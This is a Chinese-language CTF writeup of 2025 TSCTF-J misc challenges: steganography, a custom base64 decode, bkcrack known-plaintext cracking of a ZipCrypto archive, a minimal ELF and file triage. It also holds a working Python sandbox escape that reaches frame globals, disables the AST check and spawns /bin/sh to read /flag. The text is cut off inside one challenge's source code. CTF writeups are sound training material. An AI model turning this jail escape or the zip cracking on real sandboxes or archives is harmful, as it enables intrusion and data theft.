<!-- 来源：https://goodlunatic.github.io/posts/443835e/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2025-10-14 -->
# 2025 TSCTF-J Writeup

> 赛事：2025TSCTF-J ｜ 方向：misc ｜ 原文：https://goodlunatic.github.io/posts/443835e/
> 发布日期：2025-10-14 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

# 2025 TSCTF-J Writeup

作为 BUPT 的新生，当然不能错过一年一届的 TSCTF-J，于是上号打了一下（虽然有点老登炸鱼的嫌疑

自从大一那时候的校赛后，就没尝试过一个人打全方向的题了

也算是一种复健运动吧，找找当初刚学 CTF 时那种热血的感觉

| |

## Misc

### 题目名称 卢森堡的秘密

题目附件给了一张 PNG 图片，zsteg 一把梭了

TSCTF-J{Th3_sEcre7_0f_L$B!}

### 题目名称 Meow（一血）

题目附件给了一个 docx 文件，直接打开可以得到如下内容

改后缀为.zip，然后解压并打开可以得到如下提示：换了个base64的表

因此写个脚本解 base64 ，然后手动组合一下即可：``

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27
```

| import base64 from itertools import permutations custom_b64_alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/" std_b64_alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/" def custom_b64decode ( s ): trans = str . maketrans ( custom_b64_alphabet , std_b64_alphabet ) s = s . translate ( trans ) missing_padding = len ( s ) % 4 if missing_padding : s += '=' * ( 4 - missing_padding ) return base64 . b64decode ( s ) lines = [ "vfndveyTsNSk" , "mv9bBq==" , "x01LB3Dnztb3" , "xZrFq2fu" , "iseHFq==" ] for line in lines : print ( custom_b64decode ( line )) # TSCTF-J{1_Am_4_CaT_MeowMe0w!!!} |

```
import
 
base64

from
 
itertools
 
import
 
permutations

custom_b64_alphabet
 
=
 
"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/"

std_b64_alphabet
 
=
 
"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

def
 
custom_b64decode
(
s
):

 
trans
 
=
 
str
.
maketrans
(
custom_b64_alphabet
,
 
std_b64_alphabet
)

 
s
 
=
 
s
.
translate
(
trans
)

 
missing_padding
 
=
 
len
(
s
)
 
%
 
4

 
if
 
missing_padding
:

 
s
 
+=
 
'='
 
*
 
(
4
 
-
 
missing_padding
)

 
return
 
base64
.
b64decode
(
s
)

lines
 
=
 
[

 
"vfndveyTsNSk"
,

 
"mv9bBq=="
,

 
"x01LB3Dnztb3"
,

 
"xZrFq2fu"
,

 
"iseHFq=="

]

for
 
line
 
in
 
lines
:

 
print
(
custom_b64decode
(
line
))

 

# TSCTF-J{1_Am_4_CaT_MeowMe0w!!!}
```

### 题目名称 EzFix（一血）

题目附件给了一个Vmware虚拟机的虚拟磁盘镜像目录，我们主要关注 vmdk 文件

直接用 DiskGenius 挂载，在 TSCTF-J 用户的桌面上可以看到一个加密的压缩包和一个 PNG 图片

打开压缩包，Store+ZipCrypto 很明显提示了明文攻击

我们用 bkcrack 利用 PNG 文件头进行明文攻击即可

| 1 2 3 |

```
1

2

3
```

| echo 89504E470D0A1A0A0000000D49484452 | xxd -r -ps > png_header bkcrack -C flag_part2.zip -c useless.png -p png_header -o 0 bkcrack -C flag_part2.zip -c useless.png -k e9ac551e 24d21c15 097eb913 -U out.zip 123 |

```
echo
 89504E470D0A1A0A0000000D49484452 
|
 xxd -r -ps > png_header

bkcrack -C flag_part2.zip -c useless.png -p png_header -o 
0

bkcrack -C flag_part2.zip -c useless.png -k e9ac551e 24d21c15 097eb913 -U out.zip 
123
```

用密码123解压即可得到第二段 flag： 9ood_4t_B50D!!!Wdf9u}

第一段 flag 直接 strings 就行（感觉可能是非预期

综上，最后的 flag： TSCTF-J{w0w_Y0u_4rE_9ood_4t_B50D!!!Wdf9u}

### 题目名称 秃头！真是！太棒啦！（一血）

题面信息如下：

你的头发有什么用？快将这种没用的东西统统拿掉！让我看到最干净的你！ 请构建一个不超过100字节的ELF程序，使之可以输出字符串“秃头！真是！太棒啦！”。 你可以使用附件中的solve.py协助你与服务器交互。

你的头发有什么用？快将这种没用的东西统统拿掉！让我看到最干净的你！

请构建一个不超过100字节的ELF程序，使之可以输出字符串“秃头！真是！太棒啦！”。

你可以使用附件中的solve.py协助你与服务器交互。

并且题目给了如下提示：

目标字符串：b’\xe7\xa7\x83\xe5\xa4\xb4\xef\xbc\x81\xe7\x9c\x9f\xe6\x98\xaf\xef\xbc\x81\xe5\xa4\xaa\xe6\xa3\x92\xe5\x95\xa6\xef\xbc\x81'

目标字符串：b’\xe7\xa7\x83\xe5\xa4\xb4\xef\xbc\x81\xe7\x9c\x9f\xe6\x98\xaf\xef\xbc\x81\xe5\xa4\xaa\xe6\xa3\x92\xe5\x95\xa6\xef\xbc\x81'

网上找到了参考的汇编代码：https://gist.github.com/antsaasma/2578795

只不过它输出的是 Hello world

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30
```

| BITS 32 org 0x00010000 db 0x7F, "ELF" ; e_ident dd 1 ; p_type dd 0 ; p_offset dd $$ ; p_vaddr dw 2 ; e_type ; p_paddr dw 3 ; e_machine dd _start ; e_version ; p_filesz dd _start ; e_entry ; p_memsz dd 4 ; e_phoff ; p_flags _cont: mov dl, string_len ; e_shoff ; p_align int 0x80 mov al, 1 ; e_flags xor bl,bl int 0x80 ; e_ehsize dw 0x20 ; e_phentsize dw 1 ; e_phnum _start: mov al, 04 ; e_shentsize mov bl, 01 ; e_shnum mov ecx, string_start ; e_shstrndx jmp _cont string_start: db "Hello world", 0x0a string_len equ $ - string_start filesize equ $ - $$ |

```
BITS 32

 org 0x00010000

 

 db 0x7F, "ELF" ; e_ident

 dd 1 ; p_type

 dd 0 ; p_offset

 dd $$ ; p_vaddr 

 dw 2 ; e_type ; p_paddr

 dw 3 ; e_machine

 dd _start ; e_version ; p_filesz

 dd _start ; e_entry ; p_memsz

 dd 4 ; e_phoff ; p_flags

 _cont:

 mov dl, string_len ; e_shoff ; p_align

 int 0x80 

 mov al, 1 ; e_flags

 xor bl,bl

 int 0x80 ; e_ehsize

 dw 0x20 ; e_phentsize

 dw 1 ; e_phnum

 _start:

 mov al, 04 ; e_shentsize

 mov bl, 01 ; e_shnum

 mov ecx, string_start ; e_shstrndx

 jmp _cont 

 string_start:

 db "Hello world", 0x0a

 string_len equ $ - string_start

 filesize equ $ - $$
```

对照上面的代码，修改一下然后编译即可

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30
```

| BITS 32 org 0x00010000 db 0x7F, "ELF" ; e_ident dd 1 ; p_type dd 0 ; p_offset dd $$ ; p_vaddr dw 2 ; e_type dw 3 ; e_machine dd _start ; e_version dd _start ; e_entry dd 4 ; e_phoff _cont: mov dl, string_len ; e_shoff int 0x80 mov al, 1 ; e_flags xor ebx, ebx int 0x80 ; e_ehsize dw 0x20 ; e_phentsize dw 1 ; e_phnum _start: mov al, 4 ; e_shentsize mov bl, 1 ; e_shnum mov ecx, string_start ; e_shstrndx jmp _cont string_start: db 0xe7,0xa7,0x83,0xe5,0xa4,0xb4,0xef,0xbc,0x81,0xe7,0x9c,0x9f,0xe6,0x98,0xaf,0xef,0xbc,0x81,0xe5,0xa4,0xaa,0xe6,0xa3,0x92,0xe5,0x95,0xa6,0xef,0xbc,0x81, 0x0a string_len equ $ - string_start filesize equ $ - $$ |

```
BITS 32

org 0x00010000

db 0x7F, "ELF" ; e_ident

dd 1 ; p_type

dd 0 ; p_offset

dd $$ ; p_vaddr 

dw 2 ; e_type

dw 3 ; e_machine

dd _start ; e_version

dd _start ; e_entry

dd 4 ; e_phoff

_cont:

mov dl, string_len ; e_shoff

int 0x80 

mov al, 1 ; e_flags

xor ebx, ebx

int 0x80 ; e_ehsize

dw 0x20 ; e_phentsize

dw 1 ; e_phnum

_start:

mov al, 4 ; e_shentsize

mov bl, 1 ; e_shnum

mov ecx, string_start ; e_shstrndx

jmp _cont 

string_start:

db 0xe7,0xa7,0x83,0xe5,0xa4,0xb4,0xef,0xbc,0x81,0xe7,0x9c,0x9f,0xe6,0x98,0xaf,0xef,0xbc,0x81,0xe5,0xa4,0xaa,0xe6,0xa3,0x92,0xe5,0x95,0xa6,0xef,0xbc,0x81, 0x0a

string_len equ $ - string_start

filesize equ $ - $$
```

| 1 |

```
1
```

| nasm -f bin -o test.elf test.asm |

```
nasm -f bin -o test.elf test.asm
```

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14
```

| from pwn import * p = remote ( '127.0.0.1' , 49345 ) f = open ( 'test.elf' , 'rb' ) content = f . read () f . close () print ( f "ELF 文件大小: { len ( content ) } 字节" ) p . recvuntil ( '“秃头！真是！太棒啦！” \n ' . encode ()) p . send ( content ) p . interactive () |

```
from
 
pwn
 
import
 
*

p
 
=
 
remote
(
'127.0.0.1'
,
 
49345
)

f
 
=
 
open
(
'test.elf'
,
 
'rb'
)

content
 
=
 
f
.
read
()

f
.
close
()

print
(
f
"ELF 文件大小: 
{
len
(
content
)
}
 字节"
)

p
.
recvuntil
(
'“秃头！真是！太棒啦！”
\n
'
.
encode
())

p
.
send
(
content
)

p
.
interactive
()
```

### 题目名称 BadFile（一血）

题面信息如下：

在附件的每个文件夹内各有100份文件，其中各有5份存在隐私泄露或恶意代码，请你找出这15份文件，按照txt,wav,pdf的文件类型顺序，将文件名（带后缀）按照字典序用_连接后计算md5值，并使用TSCTF-J{}包裹后提交。

在附件的每个文件夹内各有100份文件，其中各有5份存在隐私泄露或恶意代码，请你找出这15份文件，按照txt,wav,pdf的文件类型顺序，将文件名（带后缀）按照字典序用_连接后计算md5值，并使用TSCTF-J{}包裹后提交。

对于 txt 文件，100 个完全可以手动一个个查看，基本上就是手机号、地址、身份证号这些

对于 PDF 文件，我们可以用以下命令转为 txt 文件，然后按照大小降序排列

| 1 |

```
1
```

| mkdir -p txt && for f in *.pdf ; do strings " $f " > "txt/ ${ f %.pdf } .txt" ; done |

```
mkdir -p txt 
&&
 
for
 f in *.pdf
;
 
do
 strings 
"
$f
"
 > 
"txt/
${
f
%.pdf
}
.txt"
;
 
done
```

然后就能看到 XSS 注入的恶意代码

对于 wav 文件，先按大小排列能找出四个，剩下的最后一个语音转文字一个个看就行

| 1 2 3 4 5 6 7 8 9 10 11 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11
```

| import os import whisper model = whisper . load_model ( "base" ) filelist = os . listdir ( 'wav' ) # print(filelist) for filename in filelist : filepath = './wav/' + filename result = model . transcribe ( filepath , language = 'zh' ) print ( filepath , result [ "text" ]) |

```
import
 
os

import
 
whisper

model
 
=
 
whisper
.
load_model
(
"base"
)

filelist
 
=
 
os
.
listdir
(
'wav'
)

# print(filelist)

for
 
filename
 
in
 
filelist
:

 
filepath
 
=
 
'./wav/'
 
+
 
filename

 
result
 
=
 
model
.
transcribe
(
filepath
,
 
language
=
'zh'
)

 
print
(
filepath
,
result
[
"text"
])
```

最后找出来的文件是下面代码里这几个，写个脚本排序然后算一下 MD5 即可

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22
```

| import hashlib txtfile = "3WQlwSaj.txt dubZ3AZn.txt nhlbNxGL.txt qtFyaGkZ.txt wlBUCOeg.txt" . split () wavfile = "2JuiKL42.wav 4UjLqeRF.wav Ew24ldS2.wav HjRtD6f3.wav RtUwEgj1.wav" . split () pdffile = "8YmxZRca.pdf mFU1SdVp.pdf w9V1ZDEd.pdf xdBqKtxe.pdf Z8P4DHre.pdf" . split () txtfile_sorted = sorted ( txtfile ) wavfile_sorted = sorted ( wavfile ) pdffile_sorted = sorted ( pdffile ) print ( "排序后的文件:" ) print ( "TXT:" , txtfile_sorted ) print ( "WAV:" , wavfile_sorted ) print ( "PDF:" , pdffile_sorted ) combined = txtfile_sorted + wavfile_sorted + pdffile_sorted filename_string = "_" . join ( combined ) print ( f " \n 连接后的字符串: { filename_string } " ) md5_hash = hashlib . md5 ( filename_string . encode ( 'utf-8' )) . hexdigest () print ( f " \n MD5 值: { md5_hash } " ) # MD5 值: 0b4a2a6431f6b94b3c1d3d50d0a45aea |

```
import
 
hashlib

txtfile
 
=
 
"3WQlwSaj.txt dubZ3AZn.txt nhlbNxGL.txt qtFyaGkZ.txt wlBUCOeg.txt"
.
split
()

wavfile
 
=
 
"2JuiKL42.wav 4UjLqeRF.wav Ew24ldS2.wav HjRtD6f3.wav RtUwEgj1.wav"
.
split
()

pdffile
 
=
 
"8YmxZRca.pdf mFU1SdVp.pdf w9V1ZDEd.pdf xdBqKtxe.pdf Z8P4DHre.pdf"
.
split
()

txtfile_sorted
 
=
 
sorted
(
txtfile
)

wavfile_sorted
 
=
 
sorted
(
wavfile
)
 

pdffile_sorted
 
=
 
sorted
(
pdffile
)

print
(
"排序后的文件:"
)

print
(
"TXT:"
,
 
txtfile_sorted
)

print
(
"WAV:"
,
 
wavfile_sorted
)

print
(
"PDF:"
,
 
pdffile_sorted
)

combined
 
=
 
txtfile_sorted
 
+
 
wavfile_sorted
 
+
 
pdffile_sorted

filename_string
 
=
 
"_"
.
join
(
combined
)

print
(
f
"
\n
连接后的字符串: 
{
filename_string
}
"
)

md5_hash
 
=
 
hashlib
.
md5
(
filename_string
.
encode
(
'utf-8'
))
.
hexdigest
()

print
(
f
"
\n
MD5 值: 
{
md5_hash
}
"
)

# MD5 值: 0b4a2a6431f6b94b3c1d3d50d0a45aea
```

TSCTF-J{0b4a2a6431f6b94b3c1d3d50d0a45aea}

### 题目名称 PyJail（一血）

题目改自 2025 Mini-L CTF PyJail

附件给的源代码如下

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62

63

64

65

66

67

68

69

70

71

72

73

74

75

76

77

78

79

80

81

82

83

84

85

86

87

88

89

90

91

92

93

94

95

96

97

98
```

| import socketserver import sys import ast import io class ASTChecker ( ast . NodeVisitor ): def visit_Attribute ( self , node ): if isinstance ( node . attr , str ) and node . attr . startswith ( "__" ): raise ValueError ( "Cannot access private attributes" ) self . generic_visit ( node ) def execute_safely ( code : str , safe_globals = None ): sys_stdout = sys . stdout sys_stderr = sys . stderr sys . stdout = io . StringIO () sys . stderr = io . StringIO () if safe_globals is None : safe_globals = { "__builtins__" : { "print" : print , "any" : any , "len" : len , "RuntimeError" : RuntimeError , "addaudithook" : sys . addaudithook , "original_stdout" : sys_stdout , "original_stderr" : sys_stderr } } try : parsed_tree = ast . parse ( code ) ASTChecker () . visit ( parsed_tree ) exec ( code , safe_globals ) output = sys . stdout . getvalue () sys . stdout = sys_stdout sys . stderr = sys_stderr return output , safe_globals except Exception as error : sys . stdout = sys_stdout sys . stderr = sys_stderr return f "Error: { str ( error ) } " , safe_globals AUDIT_CODE = """ def audit_monitor(event, args): restricted_actions = [ "import", "time.sleep", "builtins.input", "builtins.input/result", "open", "os.system", "eval", "subprocess.Popen", "subprocess.call", "subprocess.run", "subprocess.check_output" ] if event in restricted_actions or event.startswith("subprocess."): raise RuntimeError(f"Action blocked: {event} ") addaudithook(audit_monitor) """ class ClientHandler ( socketserver . BaseRequestHandler ): def _send_welcome ( self ): self . request . sendall ( b "Welcome to the Python Sandbox! \n " ) self . request . sendall ( b "Rules: No imports, no sleep, no input allowed \n\n " ) def _process_client_input ( self , audit_code , safe_globals ): while True : self . request . sendall ( b ">>> " ) try : client_code = self . request . recv ( 4096 ) . decode () . strip () if not client_code : continue if client_code . lower () == "exit" : self . request . sendall ( b "Goodbye! \n " ) break complete_code = audit_code + client_code + " \n " audit_code = "" result , safe_globals = execute_safely ( complete_code , safe_globals ) self . request . sendall ( result . encode () + b " \n " ) except Exception as error : self . request . sendall ( f "Error: { str ( error ) } \n " . encode ()) break def handle ( self ): self . _send_welcome () self . request . sendall ( b "Enter your code line by line. Use 'exit' to disconnect. \n\n " ) audit_code = AUDIT_CODE safe_globals = None self . _process_client_input ( audit_code , safe_globals ) if __name__ == "__main__" : HOST , PORT = "0.0.0.0" , 8000 with socketserver . ThreadingTCPServer (( HOST , PORT ), ClientHandler ) as server : print ( f "Server running on { HOST } : { PORT } " ) server . serve_forever () |

```
import
 
socketserver

import
 
sys

import
 
ast

import
 
io

class
 
ASTChecker
(
ast
.
NodeVisitor
):

 
def
 
visit_Attribute
(
self
,
 
node
):

 
if
 
isinstance
(
node
.
attr
,
 
str
)
 
and
 
node
.
attr
.
startswith
(
"__"
):

 
raise
 
ValueError
(
"Cannot access private attributes"
)

 
self
.
generic_visit
(
node
)

def
 
execute_safely
(
code
:
 
str
,
 
safe_globals
=
None
):

 
sys_stdout
 
=
 
sys
.
stdout

 
sys_stderr
 
=
 
sys
.
stderr

 
sys
.
stdout
 
=
 
io
.
StringIO
()

 
sys
.
stderr
 
=
 
io
.
StringIO
()

 
if
 
safe_globals
 
is
 
None
:

 
safe_globals
 
=
 
{

 
"__builtins__"
:
 
{

 
"print"
:
 
print
,

 
"any"
:
 
any
,

 
"len"
:
 
len
,

 
"RuntimeError"
:
 
RuntimeError
,

 
"addaudithook"
:
 
sys
.
addaudithook
,

 
"original_stdout"
:
 
sys_stdout
,

 
"original_stderr"
:
 
sys_stderr

 
}

 
}

 
try
:

 
parsed_tree
 
=
 
ast
.
parse
(
code
)

 
ASTChecker
()
.
visit
(
parsed_tree
)

 
exec
(
code
,
 
safe_globals
)

 
output
 
=
 
sys
.
stdout
.
getvalue
()

 
sys
.
stdout
 
=
 
sys_stdout

 
sys
.
stderr
 
=
 
sys_stderr

 
return
 
output
,
 
safe_globals

 
except
 
Exception
 
as
 
error
:

 
sys
.
stdout
 
=
 
sys_stdout

 
sys
.
stderr
 
=
 
sys_stderr

 
return
 
f
"Error: 
{
str
(
error
)
}
"
,
 
safe_globals

AUDIT_CODE
 
=
 
"""

def audit_monitor(event, args):

 restricted_actions = [

 "import", "time.sleep", "builtins.input", "builtins.input/result", "open", "os.system",

 "eval", "subprocess.Popen", "subprocess.call", "subprocess.run", "subprocess.check_output"

 ]

 if event in restricted_actions or event.startswith("subprocess."):

 raise RuntimeError(f"Action blocked: 
{event}
")

addaudithook(audit_monitor)

"""

class
 
ClientHandler
(
socketserver
.
BaseRequestHandler
):

 
def
 
_send_welcome
(
self
):

 
self
.
request
.
sendall
(
b
"Welcome to the Python Sandbox!
\n
"
)

 
self
.
request
.
sendall
(
b
"Rules: No imports, no sleep, no input allowed
\n\n
"
)

 
def
 
_process_client_input
(
self
,
 
audit_code
,
 
safe_globals
):

 
while
 
True
:

 
self
.
request
.
sendall
(
b
">>> "
)

 
try
:

 
client_code
 
=
 
self
.
request
.
recv
(
4096
)
.
decode
()
.
strip
()

 
if
 
not
 
client_code
:

 
continue

 
if
 
client_code
.
lower
()
 
==
 
"exit"
:

 
self
.
request
.
sendall
(
b
"Goodbye!
\n
"
)

 
break

 
complete_code
 
=
 
audit_code
 
+
 
client_code
 
+
 
"
\n
"

 
audit_code
 
=
 
""

 
result
,
 
safe_globals
 
=
 
execute_safely
(
complete_code
,
 
safe_globals
)

 
self
.
request
.
sendall
(
result
.
encode
()
 
+
 
b
"
\n
"
)

 
except
 
Exception
 
as
 
error
:

 
self
.
request
.
sendall
(
f
"Error: 
{
str
(
error
)
}
\n
"
.
encode
())

 
break

 
def
 
handle
(
self
):

 
self
.
_send_welcome
()

 
self
.
request
.
sendall
(
b
"Enter your code line by line. Use 'exit' to disconnect.
\n\n
"
)

 
audit_code
 
=
 
AUDIT_CODE

 
safe_globals
 
=
 
None

 
self
.
_process_client_input
(
audit_code
,
 
safe_globals
)

if
 
__name__
 
==
 
"__main__"
:

 
HOST
,
 
PORT
 
=
 
"0.0.0.0"
,
 
8000

 
with
 
socketserver
.
ThreadingTCPServer
((
HOST
,
 
PORT
),
 
ClientHandler
)
 
as
 
server
:

 
print
(
f
"Server running on 
{
HOST
}
:
{
PORT
}
"
)

 
server
.
serve_forever
()
```

网上找到官方WP：https://blog.csdn.net/2301_80160378/article/details/148563157

还有一篇关于栈帧沙箱逃逸的参考文章：https://www.cnblogs.com/gaorenyusi/p/18242719

只能说是几乎一模一样，出题人就改了个函数名，因此我们直接对着改就好了

| 1 2 3 4 5 6 7 8 9 10 11 12 13 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13
```

| a = ( a.gi_frame.f_back.f_back for i in [ 1 ]) a = [ x for x in a ][ 0 ] globals [ 'ASTChecker' ] .visit_Attribute = lambda x,y:None os = globals [ "__builtins__" ] .__import__ ( "os" ) sys = globals [ "__builtins__" ] .__import__ ( "sys" ) iter = globals [ "__builtins__" ] .iter exec = globals [ "__builtins__" ] .exec a = 'run_command = lambda cmd: ((lambda r, w, pid: ((pid == 0 and (os.close(r), os.dup2(w,' a += 'original_stdout.fileno()),os.dup2(w, original_stdout.fileno()),os.execlp("/bin/sh", "sh"' a += ', "-c", cmd) )) or (os.close(w), (output :=b"".join(iter(lambda: os.read(r, 4096), b""))' a += '.decode()),os.close(r), os.waitpid(pid, 0),output )[4] ))(*os.pipe(), os.fork()))' exec ( a ) print ( run_command ( 'cat /flag' )) |

```
a
 
=
 
(
a.gi_frame.f_back.f_back 
for
 i in 
[
1
])

a
 
=
 
[
x 
for
 x in a
][
0
]

globals
[
'ASTChecker'
]
.visit_Attribute
=
lambda x,y:None

os
=
globals
[
"__builtins__"
]
.__import__
(
"os"
)

sys
=
globals
[
"__builtins__"
]
.__import__
(
"sys"
)

iter
=
globals
[
"__builtins__"
]
.iter

exec
=
globals
[
"__builtins__"
]
.exec

a
=
'run_command = lambda cmd: ((lambda r, w, pid: ((pid == 0 and (os.close(r), os.dup2(w,'

a
+=
'original_stdout.fileno()),os.dup2(w, original_stdout.fileno()),os.execlp("/bin/sh", "sh"'

a
+=
', "-c", cmd) )) or (os.close(w), (output :=b"".join(iter(lambda: os.read(r, 4096), b""))'

a
+=
'.decode()),os.close(r), os.waitpid(pid, 0),output )[4] ))(*os.pipe(), os.fork()))'

exec
(
a
)

print
(
run_command
(
'cat /flag'
))
```

### 题目名称 ListLoadMaster（一血）

题面信息如下：

Do you know how to create list in Python? Python-3.12 x64

Do you know how to create list in Python?

Python-3.12 x64

附件给的源代码如下：

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 99 100 101 102 103 104 105 106 107 108 109 110 111 112 113 114 115 116 117 118 119 120 121 122 123 124 125 126 127 128 129 130 131 132 133 134 135 136 137 138 139 140 141 142 143 144 145 146 147 148 149 150 151 152 153 154 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

 10

 11

 12

 13

 14

 15

 16

 17

 18

 19

 20

 21

 22

 23

 24

 25

 26

 27

 28

 29

 30

 31

 32

 33

 34

 35

 36

 37

 38

 39

 40

 41

 42

 43

 44

 45

 46

 47

 48

 49

 50

 51

 52

 53

 54

 55

 56

 57

 58

 59

 60

 61

 62

 63

 64

 65

 66

 67

 68

 69

 70

 71

 72

 73

 74

 75

 76

 77

 78

 79

 80

 81

 82

 83

 84

 85

 86

 87

 88

 89

 90

 91

 92

 93

 94

 95

 96

 97

 98

 99

100

101

102

103

104

105

106

107

108

109

110

111

112

113

114

115

116

117

118

119

120

121

122

123

124

125

126

127

128

129

130

131

132

133

134

135

136

137

138

139

140

141

142

143

144

145

146

147

148

149

150

151

152

153

154
```

| import ast import socket from sys import getsizeof host = "0.0.0.0" port = 8000 server = socket . socket ( socket . AF_INET , socket . SOCK_STREAM ) server . bind (( host , port )) server . listen ( 1 ) conn , addr = server . accept () class SafeListExec : def __init__ ( self ): self . safe_globals = { "range" : range , "list" : list } self . safe_locals = {} def check_expr ( self , node ): if isinstance ( node , ast . Constant ): return isinstance ( node . value , ( int , float , str , bool , type ( None ))) elif isinstance ( node , ast . List ): return all ( self . check_expr ( elt ) for elt in node . elts ) elif isinstance ( node , ast . BinOp ) and isinstance ( node . op , ast . Mult ): return self . check_expr ( node . left ) and self . check_expr ( node . right ) elif isinstance ( node , ast . ListComp ): if not self . check_expr ( node . elt ): return False for gen in node . generators : if not isinstance ( gen . target , ast . Name ) or gen . target . id != "_" : return False if not ( isinstance ( gen . iter , ast . Call ) and isinstance ( gen . iter . func , ast . Name ) and gen . iter . func . id == "range" and all ( self . check_expr ( arg ) for arg in gen . iter . args )): return False for cond in gen . ifs : if not self . check_expr ( cond ): return False return True elif isinstance ( node , ast . Call ): if isinstance ( node . func , ast . Name ): if node . func . id in { "list" , "range" }: return all ( self . check_expr ( arg ) for arg in node . args ) return False def check_stmt ( self , node ): if isinstance ( node , ast . Assign ): if len ( node . targets ) != 1 or not isinstance ( node . targets [ 0 ], ast . Name ): return False return self . check_expr ( node . value ) elif isinstance ( node , ast . Expr ) and isinstance ( node . value , ast . Call ): call = node . value if isinstance ( call . func , ast . Attribute ): if isinstance ( call . func . value , ast . Name ) and call . func . attr in { "append" , "extend" }: return all ( self . check_expr ( arg ) for arg in call . args ) return False return False def exec ( self , code : str ): tree = ast . parse ( code , mode = "exec" ) for node in tree . body : if not self . check_stmt ( node ): raise ValueError ( "Not allowed statements: " + ast . dump ( node )) exec ( compile ( tree , "<ast>" , "exec" ), self . safe_globals , self . safe_locals ) return self . safe_locals def check_list_dim ( lst ): if not isinstance ( lst , list ): raise ValueError ( "The input must be a list" ) if not lst : return 1 if all ( not isinstance ( x , list ) for x in lst ): return 1 if all ( isinstance ( x , list ) and all ( not isinstance ( y , list ) for y in x ) for x in lst ): return 2 raise ValueError ( "Only one-dimensional or two-dimensional lists are allowed and cannot be mixed" ) def count_elements ( lst ): if not isinstance ( lst , list ): raise ValueError ( "The input must be a list" ) if not lst : return 0 if all ( not isinstance ( x , list ) for x in lst ): return len ( lst ) if all ( isinstance ( x , list ) and all ( not isinstance ( y , list ) for y in x ) for x in lst ): return sum ( len ( x ) for x in lst ) raise ValueError ( "Only one-dimensional or two-dimensional lists are allowed and cannot be mixed" ) def get_input ( dim ): conn . sendall ( b ">> " ) code = conn . recv ( 4096 ) . decode () . strip () if not code . startswith ( "lst" ): raise ValueError ( "The code must start with 'lst'" ) executor = SafeListExec () local_vars = executor . exec ( code ) if "lst" not in local_vars : raise ValueError ( "The variable 'lst' must be defined in the code" ) lst = local_vars [ "lst" ] assert check_list_dim ( lst ) == dim , "Dimension does not meet the requirements" return lst def challenge_one (): lst_a = get_input ( 1 ) length = count_elements ( lst_a ) if not getsizeof ( lst_a ) == 96 : exit ( 1 ) lst_b = get_input ( 1 ) len_b = count_elements ( lst_b ) if len_b != length or ( not getsizeof ( lst_b ) == 104 ): exit ( 1 ) lst_c = get_input ( 1 ) len_c = count_elements ( lst_c ) if len_c != length or ( not getsizeof ( lst_c ) == 120 ): exit ( 1 ) conn . sendall ( b "Challenge 1 passed! \n " ) def challenge_two (): lst_a = get_input ( 2 ) length = count_elements ( lst_a ) if not getsizeof ( lst_a ) == 64 : exit ( 1 ) lst_b = get_input ( 2 ) len_b = count_elements ( lst_b ) if len_b != length or ( not getsizeof ( lst_b ) == 96 ): exit ( 1 ) lst_c = get_input ( 2 ) len_c = count_elements ( lst_c ) if len_c != length or ( not getsizeof ( lst_c ) == 120 ): exit ( 1 ) conn . sendall ( b "Challenge 2 passed! \n " ) try : challenge_one () challenge_two () except ( ValueError , AssertionError ) as e : conn . sendall ( f " { e } " . encode ()) conn . close () server . close () exit ( 1 ) flag = open ( "/flag" , "r" , encoding = "utf-8" ) . read () . strip () conn . sendall ( f "Congratulations! Here is your flag: { flag } \n " . encode ()) conn . close () server . close () |

```
import
 
ast

import
 
socket

from
 
sys
 
import
 
getsizeof

host
 
=
 
"0.0.0.0"

port
 
=
 
8000

server
 
=
 
socket
.
socket
(
socket
.
AF_INET
,
 
socket
.
SOCK_STREAM
)

server
.
bind
((
host
,
 
port
))

server
.
listen
(
1
)

conn
,
 
addr
 
=
 
server
.
accept
()

class
 
SafeListExec
:

 
def
 
__init__
(
self
):

 
self
.
safe_globals
 
=
 
{
"range"
:
 
range
,
